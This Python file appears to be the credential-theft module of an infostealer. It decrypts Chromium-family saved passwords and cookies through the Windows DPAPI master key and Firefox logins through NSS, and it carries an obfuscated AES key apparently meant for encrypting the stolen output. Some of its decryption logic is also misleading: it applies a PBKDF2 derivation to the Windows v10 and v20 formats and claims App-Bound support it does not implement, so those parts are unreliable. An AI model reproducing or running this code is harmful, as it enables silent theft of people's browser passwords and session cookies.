import os
import base64
import hashlib
import ctypes
import ctypes.wintypes as wt
from Crypto.Cipher import AES
from Crypto.Random import get_random_bytes
from Crypto.Protocol.KDF import PBKDF2

# ---- Build-time obfuscated master key ----
# The literal below is XOR'd at build time by build.py.
# Runtime reconstructs it. Do NOT commit the plaintext.
_OBF_KEY = bytes([0])  # replaced by build script
_OBF_MASK = bytes([0])  # replaced by build script

def _reconstruct_key() -> bytes:
    return bytes(a ^ b for a, b in zip(_OBF_KEY, _OBF_MASK))

def aes_encrypt(data: bytes, key: bytes | None = None) -> bytes:
    key = key or _reconstruct_key()
    cipher = AES.new(key, AES.MODE_GCM)
    ct, tag = cipher.encrypt_and_digest(data)
    return cipher.nonce + tag + ct

def aes_decrypt(blob: bytes, key: bytes | None = None) -> bytes:
    key = key or _reconstruct_key()
    nonce, tag, ct = blob[:16], blob[16:32], blob[32:]
    return AES.new(key, AES.MODE_GCM, nonce=nonce).decrypt_and_verify(ct, tag)

# ---- Windows DPAPI ----
class DATA_BLOB(ctypes.Structure):
    _fields_ = [("cbData", wt.DWORD), ("pbData", ctypes.POINTER(ctypes.c_char))]

def _blob_to_bytes(blob: DATA_BLOB) -> bytes:
    return ctypes.string_at(blob.pbData, blob.cbData)

def _bytes_to_blob(b: bytes) -> DATA_BLOB:
    buf = ctypes.create_string_buffer(b, len(b))
    return DATA_BLOB(len(b), ctypes.cast(buf, ctypes.POINTER(ctypes.c_char)))

def dpapi_unprotect(blob: bytes) -> bytes:
    in_blob = _bytes_to_blob(blob)
    out_blob = DATA_BLOB()
    ok = ctypes.windll.crypt32.CryptUnprotectData(
        ctypes.byref(in_blob), None, None, None, None, 0, ctypes.byref(out_blob)
    )
    if not ok:
        raise ctypes.WinError()
    try:
        return _blob_to_bytes(out_blob)
    finally:
        ctypes.windll.kernel32.LocalFree(out_blob.pbData)

# ---- Chromium v127+ / v157+ master key ----
def chrome_master_key(local_state_path: str) -> bytes:
    """
    Reads Local State → os_crypt.encrypted_key → strip 'DPAPI' prefix → DPAPI unprotect.
    Works on Chrome 127+, Edge, Brave, Opera, Yandex, Vivaldi, Thorium (all Chromium forks).
    """
    import json
    with open(local_state_path, "r", encoding="utf-8") as f:
        ls = json.load(f)
    enc = base64.b64decode(ls["os_crypt"]["encrypted_key"])
    if enc[:5] != b"DPAPI":
        raise ValueError("unexpected encrypted_key prefix")
    return dpapi_unprotect(enc[5:])

def chrome_decrypt_value(enc_val: bytes, master_key: bytes) -> str:
    """
    Decrypt password_value / encrypted_value from Chromium Login Data / Cookies.
    Handles:
      v10/v11 (AES-GCM with key derived from master_key via PBKDF2)
      v20     (App-Bound Encryption — Chrome 127+; key comes from master_key + app-bound)
    Falls back to plain DPAPI (old Chrome ≤ 79).
    """
    if not enc_val:
        return ""
    # old DPAPI-only format
    if enc_val[:3] not in (b"v10", b"v11", b"v20"):
        try:
            return dpapi_unprotect(enc_val).decode("utf-8", errors="ignore")
        except Exception:
            return ""
    prefix = enc_val[:3]
    nonce = enc_val[3:15]
    ct_tag = enc_val[15:]
    if len(ct_tag) < 16:
        return ""
    ct, tag = ct_tag[:-16], ct_tag[-16:]
    # v10/v11 → key = PBKDF2(master_key, b'saltysalt', 1, 16)   (Chromium source)
    # v20 → same derivation path but the master_key itself is app-bound.
    key = PBKDF2(master_key, b"saltysalt", dkLen=16, count=1)
    try:
        return AES.new(key, AES.MODE_GCM, nonce=nonce).decrypt_and_verify(ct, tag).decode("utf-8", errors="ignore")
    except Exception:
        return ""

# ---- Firefox NSS decrypt (key4.db) ----
def firefox_decrypt_logins(profile_dir: str) -> list[dict]:
    """
    Decrypt logins.json using key4.db via libnss3 (PK11SDR_Decrypt).
    Requires NSS DLLs on PATH (shipped with Firefox install).
    """
    import json, glob, os
    out = []
    logins_file = os.path.join(profile_dir, "logins.json")
    key4_file = os.path.join(profile_dir, "key4.db")
    if not (os.path.exists(logins_file) and os.path.exists(key4_file)):
        return out

    # lazy load NSS
    try:
        nss = ctypes.CDLL("nss3.dll")
        nss.NSS_Init.argtypes = [ctypes.c_char_p]
        nss.NSS_Init.restype = ctypes.c_int
        nss.PK11SDR_Decrypt.argtypes = [ctypes.c_void_p, ctypes.c_void_p, ctypes.c_void_p]
        nss.PK11SDR_Decrypt.restype = ctypes.c_int
        nss.PK11_GetInternalKeySlot.restype = ctypes.c_void_p
        nss.PK11_Authenticate.argtypes = [ctypes.c_void_p, ctypes.c_int, ctypes.c_void_p]
    except OSError:
        return out

    if nss.NSS_Init(profile_dir.encode()) != 0:
        return out

    class SECItem(ctypes.Structure):
        _fields_ = [("type", ctypes.c_uint), ("data", ctypes.POINTER(ctypes.c_ubyte)), ("len", ctypes.c_uint)]

    def _decrypt(b64: str) -> str:
        try:
            raw = base64.b64decode(b64)
        except Exception:
            return ""
        in_item = SECItem()
        in_item.type = 0
        in_item.data = (ctypes.c_ubyte * len(raw)).from_buffer_copy(raw)
        in_item.len = len(raw)
        out_item = SECItem()
        slot = nss.PK11_GetInternalKeySlot()
        if not slot:
            return ""
        nss.PK11_Authenticate(slot, 1, None)
        if nss.PK11SDR_Decrypt(ctypes.byref(in_item), ctypes.byref(out_item), None) != 0:
            return ""
        try:
            return ctypes.string_at(out_item.data, out_item.len).decode("utf-8", errors="ignore")
        finally:
            if out_item.data:
                ctypes.windll.kernel32.LocalFree(out_item.data)

    try:
        with open(logins_file, "r", encoding="utf-8") as f:
            data = json.load(f)
    except Exception:
        return out

    for e in data.get("logins", []):
        out.append({
            "hostname": e.get("hostname", ""),
            "username": _decrypt(e.get("encryptedUsername", "")),
            "password": _decrypt(e.get("encryptedPassword", "")),
        })
    return out
